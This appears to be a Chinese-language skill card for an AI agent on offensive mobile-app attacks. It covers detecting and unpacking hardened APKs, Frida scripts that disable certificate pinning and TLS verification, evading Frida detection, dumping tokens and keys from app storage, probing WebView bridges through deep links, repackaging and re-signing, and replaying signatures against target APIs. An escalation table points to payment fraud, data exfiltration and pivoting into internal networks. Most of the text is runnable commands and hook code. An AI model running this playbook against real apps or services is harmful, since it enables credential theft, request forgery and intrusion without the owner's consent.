---
name: mobile-app-attack
aliases: ["包被加固了怎么脱", "Burp里全是握手失败", "要过证书固定怎么搞", "重打包过签怎么搞"]
description: >-
  手上是 APK/IPA/小程序包、要动客户端运行时时加载。触发：包被加固（libjiagu/libSecShell/libDexHelper）、
  Burp 里全是 `TLS handshake failed` 或 App 直接断网、要过证书固定、`frida-server` 推上去没反应、
  要取 SharedPreferences/Keystore/Keychain 里的 token、WebView 开了 `addJavascriptInterface`、
  深链能拉起页面但参数没人校验、要重打包改逻辑或过签、sign 在 so 里算不出来。
  产出：设备上可复现的客户端证据（明文流量 / 明文凭据 / 桥调用回显 / 重打包可运行）+ API 契约与 sign 复现。
group: nonweb
chain_stage: ② 边界突破·移动面
absorbed:
  - hermes-skills/security/offensive-mobile（原 `mobile` 目录位）
  - mobile-app-security-testing（Android 静态+动态 / iOS Mach-O+LLDB / 加固脱壳 / WebView-IPC）
  - android-pentesting-tricks（SSL pinning / 组件导出 / WebView / Intent 重定向 / root 绕过 / 备份提取）
  - ios-pentesting-tricks（Keychain 保护类 / URL Scheme 劫持 / Universal Links / 运行时 hook）
version: 1.0.0
---

# 移动端客户端攻击（APK / IPA / 小程序）

## 一、触发信号

- 服务端面已经很硬，但目标有客户端：`*.apk` / `*.ipa` / `*.wxapkg` 能从官网、落地页、`/uploads/` 下到。
- 抓包断在握手：Burp/Charles 里 `Client closed the connection before a request was made`、`TLS handshake failed`、App 弹"网络异常"。
- 设备侧现象：装完就闪退（root/模拟器检测）、登录后功能被降级、`frida-ps -U` 看不到目标进程、attach 后立刻退出（ptrace 自占坑）。
- 静态侧现象：`classes.dex` 只有几百字节的壳类、`lib/` 全是 `libjiagu*.so`、业务字符串全在 `libapp.so`。
- 目标形态（先判型再动手）：原生 Java/Kotlin、Flutter（`libapp.so`）、React Native（`index.android.bundle`）、uni-app/H5 套壳（`app-service.js`）、小程序（`wxapkg` + 云开发）。

## 二、判据

| 档 | 门槛 |
|---|---|
| `app-confirmed` | 设备上拿到可复现证据：① Burp 里看到目标域名的完整请求/响应体（不是统计域）；② `run-as`/frida 读出的明文凭据、Keystore/Keychain 条目；③ WebView 桥从 JS 侧调通并产生 app 权限下的动作；④ 重打包改了逻辑仍能运行且观察到变化。四条任一，附命令 + 截图 + App 版本 + `sha256`。 |
| `api-contract` | baseURL + 一批端点 + 鉴权/固定头 + sign 算法，且**服务端接受**自己算的签名（一次成功 + 一次故意错签被拒，阴性对照）。算法只抄出来本地跑通不算。 |
| `hint` | 只解出包结构/加固类型/第三方 SDK 域；或 Frida 能 attach 但被检测后降级；或只有 `unzip -l` 里的 so 名字。 |
| `false-positive` | 拦到的是统计/推送/崩溃上报 SDK 域；objection 显示 pinning disabled 但流量仍空（App 走原生 socket/QUIC，没被 Java 层 hook 到）；把 `api.bspapp.com`、`schemas.android.com` 当目标资产；重打包崩在签名自检却记成"绕过成功"。 |

硬门槛：客户端成果必须**在设备上**复现（`adb -s <DEVICE>` 或 frida 会话里看到回显），只在静态文件里读到的字符串最高到 `hint`。

## 三、命令

```bash
DEV=<DEVICE>; PKG=<APP>; W=$HOME/mob/$(date -u +%Y%m%d); mkdir -p "$W"/{apk,out,dump,log}; cd "$W"
adb devices; adb -s $DEV shell getprop ro.product.cpu.abi; adb -s $DEV shell getprop ro.build.version.release
```
### 3.1 解包与加固识别
```bash
unzip -l apk/<APP>.apk | grep -cE '\.dex$'                                  # 真 dex 数（1~3 正常）
unzip -l apk/<APP>.apk | grep -iE 'libjiagu|libshella|libSecShell|libDexHelper|libnesec|libexec|libprotect'
unzip -l apk/<APP>.apk | grep -E 'assets/apps/__UNI__|index\.android\.bundle|libapp\.so|libflutter\.so'
aapt dump badging apk/<APP>.apk | grep -E '^package|launchable-activity|targetSdkVersion'
apktool d -f -o out/smali apk/<APP>.apk >/dev/null 2>&1; jadx -d out/jadx --no-res apk/<APP>.apk >/dev/null 2>&1
grep -rE 'DexClassLoader|PathClassLoader|loadDex' out/jadx --include=*.java | head    # 插件化/动态加载
```
判型：`libapp.so` 在 → Flutter（业务在 so）；`index.android.bundle` 在 → RN（Hermes 字节码）；`__UNI__*/www/app-service.js` 在 → uni-app（业务全在 JS）；命中加固 so 名单 → 先脱壳 `frida-dexdump -U -f $PKG -o dump/dex/` 再静态。
### 3.2 证书固定绕过
```bash
objection -g $PKG explore          # 一键：android sslpinning disable / root disable / keystore list
```
```javascript
// pinning.js —— 三层落点，任一层补上就够打通流量
Java.perform(function () {
  try { Java.use('okhttp3.CertificatePinner').check.overload('java.lang.String','java.util.List')
        .implementation = function (h, p) { console.log('[pinner] ' + h); }; } catch (e) {}
  try { Java.use('com.android.org.conscrypt.TrustManagerImpl').checkTrustedRecursive
        .implementation = function () { return Java.use('java.util.ArrayList').$new(); }; } catch (e) {}
  try { Java.use('javax.net.ssl.SSLContext').init.overload('[Ljavax.net.ssl.KeyManager;','[Ljavax.net.ssl.TrustManager;','java.security.SecureRandom')
        .implementation = function (k, t, r) { this.init(k, Java.array('javax.net.ssl.TrustManager', [null]), r); }; } catch (e) {}
  try { Java.use('android.webkit.WebViewClient').onReceivedSslError.implementation = function (v, h, e) { h.proceed(); }; } catch (e) {}
});
// 原生层（Flutter/BoringSSL/自实现校验）：verify 关成 SSL_VERIFY_NONE
var sv = Module.findExportByName(null, 'SSL_CTX_set_verify');
if (sv) Interceptor.replace(sv, new NativeCallback(function () { return 0; }, 'void', ['pointer','int','pointer']));
```
```bash
frida -U -f $PKG -l pinning.js --no-pause             # spawn 模式，赶在业务初始化前 hook；多设备换 -D $DEV
# 系统 CA 方案（可写 system 分区）：把代理证书塞进系统信任库
hash=$(openssl x509 -inform PEM -subject_hash_old -in burp.pem | head -1)
adb -s $DEV push burp.pem /sdcard/${hash}.0
adb -s $DEV shell "mount -o rw,remount /system; cp /sdcard/${hash}.0 /system/etc/security/cacerts/${hash}.0; chmod 644 /system/etc/security/cacerts/${hash}.0"
```
### 3.3 frida-server 起法与连接
```bash
frida --version                                                   # 客户端与服务端版本必须完全一致
adb -s $DEV push frida-server-<VER>-android-arm64 /data/local/tmp/fs
adb -s $DEV shell "chmod 755 /data/local/tmp/fs && /data/local/tmp/fs -l 0.0.0.0:8888 &"
adb -s $DEV forward tcp:8888 tcp:8888
frida -H 127.0.0.1:8888 -f $PKG -l pinning.js --no-pause           # 改名+自定义端口，躲 27042 扫描
frida-ps -H 127.0.0.1:8888 -ai | grep -i $PKG
objection patchapk -s apk/<APP>.apk && adb -s $DEV install -r apk/<APP>.objection.apk   # 无 root：gadget 重签
```
被检测的三种对策：`ptrace` 自占坑 → spawn 模式先 hook `ptrace` 返回 0；文件/进程名扫描 → 改名换目录；端口/D-Bus 扫描 → `-l 0.0.0.0:8888` + `adb forward`。
### 3.4 本地存储与 Keystore / Keychain 取值
```bash
adb -s $DEV shell "run-as $PKG ls -la /data/data/$PKG"                    # debuggable 才有 run-as
adb -s $DEV shell "run-as $PKG cat /data/data/$PKG/shared_prefs/*.xml" | grep -iE 'token|key|pwd|uid'
adb -s $DEV exec-out run-as $PKG cat /data/data/$PKG/databases/<DB> > dump/local.db
sqlite3 dump/local.db ".tables" "select * from <TABLE> limit 5;"
adb -s $DEV backup -f dump/b.ab -apk $PKG && dd if=dump/b.ab bs=24 skip=1 | openssl zlib -d > dump/b.tar   # allowBackup 路线
```
```javascript
// keystore.js —— Keystore 私钥取不出（TEE 保护），改抓"用它解出来的明文"
Java.perform(function () {
  Java.use('javax.crypto.spec.SecretKeySpec').$init.overload('[B','java.lang.String')
    .implementation = function (k, a) { console.log('[aeskey] ' + a + ' ' + hex(k)); return this.$init(k, a); };
  Java.use('javax.crypto.Cipher').doFinal.overload('[B').implementation = function (b) {
    var r = this.doFinal(b); console.log('[plain] ' + hex(r)); return r; };
});
function hex(b) { var s=''; for (var i=0;i<b.length;i++) s += ('0'+(b[i]&0xff).toString(16)).slice(-2); return s; }
```
```bash
objection -g <APP> explore         # iOS：ios keychain dump --json / env
```
### 3.5 WebView 与 JS Bridge 攻击面
```bash
grep -rnE 'addJavascriptInterface|setJavaScriptEnabled|setAllowFileAccess|setAllowUniversalAccessFromFileURLs' out/jadx --include=*.java | head -20
grep -rnE 'shouldOverrideUrlLoading|onReceivedSslError|loadUrl\(|evaluateJavascript' out/jadx --include=*.java | head -20
adb -s $DEV shell am start -W -a android.intent.action.VIEW -d "<SCHEME>://webview?url=https://<TARGET>/x.html" -n $PKG/<ACTIVITY>
```
```javascript
// webview.js —— 先看桥注册了哪些名字，再看 URL 校验是否可绕
Java.perform(function () {
  var WV = Java.use('android.webkit.WebView');
  WV.addJavascriptInterface.implementation = function (o, n) { console.log('[bridge] ' + n + ' -> ' + o.$className); return this.addJavascriptInterface(o, n); };
  WV.loadUrl.overload('java.lang.String').implementation = function (u) { console.log('[loadUrl] ' + u); return this.loadUrl(u); };
  Java.use('android.webkit.WebViewClient').shouldOverrideUrlLoading.overload('android.webkit.WebView','java.lang.String')
    .implementation = function (v, u) { console.log('[nav] ' + u); return false; };
});
```
命中后的链：深链把 `url` 参数带进 WebView（`shouldOverrideUrlLoading` 没做 scheme 白名单）→ 加载自己的页面 → JS 侧调 `<BRIDGE>.<METHOD>(...)` → 以 app 权限发请求/写文件。API 17+ 只暴露带 `@JavascriptInterface` 的方法，逐个看桥方法有没有做来源与参数校验。
### 3.6 重打包与签名
```bash
apktool b -o dump/patched.apk out/smali/
keytool -genkeypair -keystore dump/test.keystore -alias t -keyalg RSA -keysize 2048 -validity 365 \
        -storepass <PASS> -keypass <PASS> -dname "CN=<APP>"
zipalign -f -p 4 dump/patched.apk dump/aligned.apk
apksigner sign --ks dump/test.keystore --ks-pass pass:<PASS> --out dump/signed.apk dump/aligned.apk
apksigner verify --print-certs dump/signed.apk
adb -s $DEV uninstall $PKG && adb -s $DEV install -r dump/signed.apk      # 签名变了必须卸载重装
codesign -f -s "<CERT>" --entitlements dump/ent.plist dump/Payload/<APP>.app   # iOS：entitlements 与描述文件配套
```
`apksigner verify` 通过只说明包签对了，不代表 App 自己的完整性校验放行——被改后崩在启动页就先查签名/hash 自检点，用 3.5 的 hook 让校验恒通过再谈逻辑改动。
### 3.7 API 契约提取与 sign 复现
```javascript
// sign.js —— 从运行时抓签名函数的入参与结果，比静态翻 smali 快
Java.perform(function () {
  Java.enumerateLoadedClassesSync().filter(function (c) { return /sign|crypt|sec/i.test(c); })
    .slice(0, 40).forEach(function (c) { console.log('[cls] ' + c); });
  var S = Java.use('<SIGNCLASS>');
  S['<SIGNMETHOD>'].overloads.forEach(function (o) {
    o.implementation = function () { var a = [].slice.call(arguments).map(String).join(' | ');
      var r = o.apply(this, arguments); console.log('[sign] in=' + a + ' out=' + r); return r; };
  });
});
```
```bash
# 契约核对：同一个端点用自己算的签名打一次，再用错签打一次
curl -s -o /dev/null -w 'ok:%{http_code}\n'  -H "X-Sign: <SIGN>" -H "X-Ts: <TS>" "https://<TARGET>/<PATH>?uid=<UID>"
curl -s -o /dev/null -w 'bad:%{http_code}\n' -H "X-Sign: 00000000000000000000000000000000" -H "X-Ts: <TS>" "https://<TARGET>/<PATH>?uid=<UID>"
```
错签必须被拒（4xx/业务错误码），否则那不是签名闸，是装饰。拼接顺序与盐只在 hook 到的入参邻域里取，不靠猜。

## 四、升级路径

| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| 明文流量（Burp 有响应体） | 接口面全集：IDOR/越权/导出接口 | `authz/idor-bola`、`api-data-exfil` |
| 端点 + 鉴权头 + sign 可复现 | 任意请求可伪造，打支付/业务逻辑 | `biz/payment-integrity`、`auth/session-token-lifecycle` |
| 新 baseURL / 测试环境域名 | 互联网面重铺 | `recon/asset-family-expansion` |
| 后台路径（`/admin/`、`/operator/`） | 登录闸与账号面 | `authz/admin-panel-gate` |
| 桥方法可调、app 权限动作可触发 | 客户端到后端的越权动作 | `authz/bfla-vertical` |
| 包里有内网地址 / DB 连接串 | 隧道进内网 | `postexp/tunnel-c2` → `internal-pivot-scan` |
| 硬编码 AK/SK、云开发环境 ID | 云面 | `nonweb/cloud-iam-privesc`、`file/object-storage-unauth` |

## 五、常见假阴性

1. **只在模拟器上测就判"没接口"**：模拟器被检测后走降级分支，接口不返回数据。换真机 + Magisk DenyList 重测，或先过 3.3 的检测绕过。
2. **objection 显示 pinning disabled 但流量还是空**：App 用原生 socket、Cronet/QUIC 或自实现校验，Java 层 hook 没参与握手。上 3.2 的原生 `SSL_CTX_set_verify`，或关掉 QUIC 走 TCP。
3. **`unzip -l` 只看 `classes.dex` 就判"包里没东西"**：Flutter 业务在 `libapp.so`、RN 在 `index.android.bundle`、uni-app 在 `app-service.js`。按 3.1 判型换目标文件。
4. **重打包后启动即崩，就判"加固打不动"**：先分清是签名自检、hash 自检、还是 so 完整性校验（logcat 看崩在哪个 so/类）。分不清就把三类检测点一起 hook 上再试。
5. **`run-as` 报错就判"取不到数据"**：非 debuggable 包直接拒 `run-as`。走 `adb backup`（`allowBackup=true` 时），或用 frida 在 app 上下文里 `open()` 读——同一个目录，权限来源不同。
6. **Keystore 里 `list` 是空的就判"没有凭据"**：Keystore 只放 TEE 别名，业务 token 多在 SharedPreferences / MMKV / Room / 自研加密文件里。按 3.4 的存储清单逐个翻。

## 六、清理与留痕

- 卸干净：`adb uninstall $PKG` 卸重打包版本，`adb -s $DEV shell rm -f /data/local/tmp/fs`，撤销 `adb forward`，删掉装进 `/system/etc/security/cacerts/` 的代理证书（记下 hash 文件名）。
- 恢复设备状态：撤 Magisk DenyList 里的测试项、还原 `build.prop` 改动、关掉 remain-mounted 的 system 分区。
- 留证据四件套：包 `sha256` + 包名 + 版本号 + 下载 URL；Burp 里那条请求的原始报文；设备侧命令与回显截图（`adb -s <DEVICE> shell ...` 原文）；hook 脚本与它打印的关键行。
- 凭据只进本机凭据库并写 `secret_ref`，报告里打码后 4 位；脱壳 dump 目录（体积大且含个人数据）用完即删，只留契约文件。
- 每次改动追加进 `log/04-mobile.md`：改了什么、hook 了哪个点、结果如何，旧行不覆盖。

## 七、与相邻卡的分工

- `recon/mobile-apk-contract`：静态取 baseURL/端点/固定头/sign 骨架；本卡只做**运行时验证**（hook 到入参、真请求被接受）与客户端运行时面（Bridge、存储、重打包）。同一份契约两边都有时，以服务端实测为准。
- 材料层 `mobile-app-security-testing`、`android-pentesting-tricks`、`ios-pentesting-tricks` 是本书素材；本卡把它们的命令收敛成"能判档、能落库"的一条线。
- 服务端漏洞归服务端卡：`authz/idor-bola`、`biz/payment-integrity`、`api-data-exfil`；本卡只负责把请求造出来。
- 不走 App 的网络面（WiFi/BLE/433）归 `nonweb/wireless-rf`；App 里挖出的内网地址交给 `postexp/tunnel-c2`。
- 客户端持久化与远控归 `postexp/av-edr-evasion`、`postexp/memory-shell-implant`，本卡不碰植入侧。
